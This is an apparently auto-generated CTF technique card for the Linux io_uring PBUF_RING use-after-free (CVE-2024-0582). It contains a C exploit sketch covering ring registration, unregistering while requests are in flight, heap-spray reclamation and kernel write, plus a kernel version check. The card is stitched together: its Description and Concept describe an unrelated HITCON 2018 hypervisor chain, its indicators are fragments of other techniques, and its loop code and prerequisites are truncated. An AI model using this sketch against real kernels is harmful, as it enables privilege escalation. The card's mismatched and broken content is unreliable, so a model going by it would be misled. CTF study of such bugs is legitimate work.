# CTF Pwn - Linux Kernel Exploitation - io uring PBUF RING Use-After-Free — CVE-2024-0582 (KernelCTF 2024)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-388C5F22C8F94331`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/kernel.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#kernel-stack-overflow-and-canary-leak
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Skills
**Difficulty:** 

## Description

A three-layer challenge (user.elf → kernel.bin → hypervisor) restricts direct hypercalls from userspace via a whitelist enforced in kernel.bin. The attacker (1) corrupts a RPN-calculator user-mode program to write arbitrary bytes into its GOT, (2) uses that write to break out to kernel mode, and (3) from kernel mode issues a hypercall directly by executing out dx, eax on I/O ports 0x8000..0x80FF, which the hypervisor handles as a syscall dispatch. The final twist: the hypervisor only accepts strings that already live in kernel memory, so a deliberately failing open() syscall is used to seed a kernel buffer with the target path before re-invoking the hypercall with that buffer address.

## Concept

A three-layer challenge (user.elf → kernel.bin → hypervisor) restricts direct hypercalls from userspace via a whitelist enforced in kernel.bin. The attacker (1) corrupts a RPN-calculator user-mode program to write arbitrary bytes into its GOT, (2) uses that write to break out to kernel mode, and (3) from kernel mode issues a hypercall directly by executing out dx, eax on I/O ports 0x8000..0x80FF, which the hypervisor handles as a syscall dispatch. The final twist: the hypervisor only accepts strings that already live in kernel memory, so a deliberately failing open() syscall is used to seed a kernel buffer with the target path before re-invoking the hypercall with that buffer address.

## Objective

Apply the documented User-Kernel-Hypervisor Chain via I/O Port Hypercalls (HITCON 2018) technique when a challenge shows the same pattern.

## Prerequisites

- Key insight: Before writing any exploit, check the QEMU launch script for enabled mitigations (smep, smap, kpti, kaslr) and the oops=panic flag. These determine which exploitation techniques are viable. Disable all mitigations for initial debugging, then re-enable them one by one. Standard QEMU launch script for kernel challenge debugging: s enables GDB on port 1234 (target remote :1234) append "n

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- mirrors userland stack overflows but with kernel-specific register state management.
- Kernel Stack Overflow and Canary Leak
- (or the internal core_pattern variable) with a pipe command. When a process crashes, the kernel executes the specified command as root to handle the core dump.
- core pattern Overwrite
- Kernel module allocates kmalloc(content_length) but copies 0x40 + content_length bytes (header + body), causing a 0x40-byte heap overflow into adjacent slab objects.
- Kernel Heap Overflow via kmalloc Size Mismatch (PlaidCTF 2013)
- is always: (1) find operation where verifier prediction differs from hardware, (2) multiply the difference to create useful offsets, (3) add to map pointer for kernel memory access
- eBPF Verifier Bypass Exploitation (UIUCTF 2021, D^3CTF 2022)
- A three-layer challenge (user.elf → kernel.bin → hypervisor) restricts direct hypercalls from userspace via a whitelist enforced in kernel.bin. The attacker (1) corrupts a RPN-calc
- User-Kernel-Hypervisor Chain via I/O Port Hypercalls (HITCON 2018)
- "Green Computing" style challenges boot a kernel with attacker-controlled ACPI tables. Embed shellcode inside a DSDT OperationRegion(SystemMemory, ...) and write it into kernel mem
- ACPI DSDT Shellcode Injection for Privilege Escalation (hxp 2018)
- Bug: fcntl64 on ARM Linux set KERNEL_DS via set_fs() and never restored it. Exploit: fork a child that calls fcntl64, then have the child write arbitrary kernel addresses through a
- ARM fcntl64 set fs() CVE-2015-8966 Pipe Exfil (Insomnihack 2019)
- (KernelCTF 2024):
- io uring PBUF RING Use-After-Free — CVE-2024-0582 (KernelCTF 2024)

## Tools

gdb, file, python, pwntools, strings

## Phases

### analysis: Recognize io uring PBUF RING Use-After-Free — CVE-2024-0582 (KernelCTF 2024)

(KernelCTF 2024):

### exploitation: io uring PBUF RING Use-After-Free — CVE-2024-0582 (KernelCTF 2024)

Apply the documented io uring pbuf ring use-after-free — cve-2024-0582 (kernelctf 2024) technique with challenge-specific parameters and inspect the result.

```c
// 1. Register a PBUF_RING of size 0x1000
struct io_uring_params p = {};
int ring_fd = io_uring_setup(8, &p);
struct io_uring_buf_ring *br;
posix_memalign((void**)&br, 4096, 4096);
io_uring_register_buf_ring(ring_fd, &(struct io_uring_buf_reg){
    .ring_addr = (unsigned long)br,
    .ring_entries = 16,
    .bgid = 1,
});

// 2. Spray blocking PROVIDE_BUFFERS that pin the ring
for (int i = 0; i flags |= IOSQE_IO_LINK; // keep request pending
}
io_uring_submit(ring_fd);

// 3. Unregister while requests are still in-flight → UAF free of io_buffer_list
io_uring_unregister_buf_ring(ring_fd, 1); // kfree(bl) but sqes still reference bl->bufs

// 4. Heap spray to reclaim UAF slot (e.g., msg_msg, seq_operations, cred)
spray_kmalloc_1024(controlled_data); // reclaim io_buffer_list with fake buf_ring pointer

// 5. Complete pending requests — kernel writes to reclaimed buffer as if it were buf_ring
//    → arbitrary kernel write (controlled bid offset) or info leak via IORING_OP_READ
```

### analysis: io uring PBUF RING Use-After-Free — CVE-2024-0582 (KernelCTF 2024) (implementation 2)

Apply the documented io uring pbuf ring use-after-free — cve-2024-0582 (kernelctf 2024) technique with challenge-specific parameters and inspect the result.

```bash
# Vulnerable kernels: 6.4 - 6.6.13, 6.7 prior to 6.7.2
uname -r
# Check patch: io_uring/io_uring.c should have io_buffer_list_put() + synchronize
grep -n "io_buffer_list_put\|pbuf.*ref" io_uring/register.c
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/kernel.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#kernel-stack-overflow-and-canary-leak
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#core-pattern-overwrite
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#kernel-heap-overflow-via-kmalloc-size-mismatch-plaidctf-2013
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#ebpf-verifier-bypass-exploitation-uiuctf-2021-d3ctf-2022
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#user-kernel-hypervisor-chain-via-io-port-hypercalls-hitcon-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#acpi-dsdt-shellcode-injection-for-privilege-escalation-hxp-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#arm-fcntl64-set-fs-cve-2015-8966-pipe-exfil-insomnihack-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/kernel.md#io-uring-pbuf-ring-use-after-free-cve-2024-0582-kernelctf-2024

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
